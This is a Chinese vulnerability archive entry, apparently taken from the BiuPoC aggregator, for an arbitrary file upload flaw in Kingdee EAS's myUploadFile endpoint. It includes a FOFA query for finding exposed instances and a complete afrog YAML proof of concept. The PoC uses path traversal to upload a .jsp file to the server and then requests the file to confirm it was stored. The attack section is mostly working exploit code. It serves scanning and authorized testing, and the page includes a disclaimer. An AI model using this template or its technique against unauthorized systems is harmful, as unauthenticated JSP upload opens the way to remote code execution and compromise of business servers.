---
title: 'kingdee-eas-myuploadfile-fileupload: 金蝶EAS myUploadFile接口任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 金蝶
product: kingdee-eas
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingdee-eas-myuploadfile-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/Q__W_Dmj25rz4XOOqTx1vNLntUY-H5X9SYWjX_uqvE6AtThGqaIel1-PNZMAVKEkUn4ocGdEr-5fL3-26aNRkLNa6h_NfD-uEj-iRFg7xIjvikTI-anMwEaq93-0VJDiX_w2
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6EAS%20myUploadFile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://stack.chaitin.com/poc/detail/3630
- https://www.cnblogs.com/pursue-security/p/17764741.html
- https://cn-sec.com/archives/2110692.html
- https://security.zone.ci/vulns/msec/307903.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E8%9D%B6OA-EAS%E7%B3%BB%E7%BB%9F-uploadLogo.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/spmonkey/p/17843406.html
- https://cn-sec.com/archives/2572160.html
---

# kingdee-eas-myuploadfile-fileupload: 金蝶EAS myUploadFile接口任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q__W_Dmj25rz4XOOqTx1vNLntUY-H5X9SYWjX_uqvE6AtThGqaIel1-PNZMAVKEkUn4ocGdEr-5fL3-26aNRkLNa6h_NfD-uEj-iRFg7xIjvikTI-anMwEaq93-0VJDiX_w2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kingdee-eas
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title=="EAS系统登录"

## PoC

```yaml
id: kingdee-eas-myuploadfile-fileupload

info:
  name: 金蝶EAS myUploadFile接口任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: title=="EAS系统登录"
  tags: kingdee,fileupload
  created: 2023/10/13

set:
  randstr: randomLowercase(12)
  randbody: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /easportal/buffalo/%2e%2e/cm/myUploadFile.do
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"myFile\"; filename=\"{{randstr}}.jsp\"\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: true
  r1:
    request:
      method: GET
      path: /easportal/buffalo/../{{randstr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_kingdee-eas-myuploadfile-fileupload-金蝶eas-myuploadfile接口任意文件上传.yaml`](../../pocs/2025/2025_kingdee-eas-myuploadfile-fileupload-金蝶eas-myuploadfile接口任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingdee-eas-myuploadfile-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E8%9D%B6/%E9%87%91%E8%9D%B6EAS%20myUploadFile%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://stack.chaitin.com/poc/detail/3630
- https://www.cnblogs.com/pursue-security/p/17764741.html
- https://cn-sec.com/archives/2110692.html
- https://security.zone.ci/vulns/msec/307903.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E8%9D%B6OA-EAS%E7%B3%BB%E7%BB%9F-uploadLogo.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/spmonkey/p/17843406.html
- https://cn-sec.com/archives/2572160.html
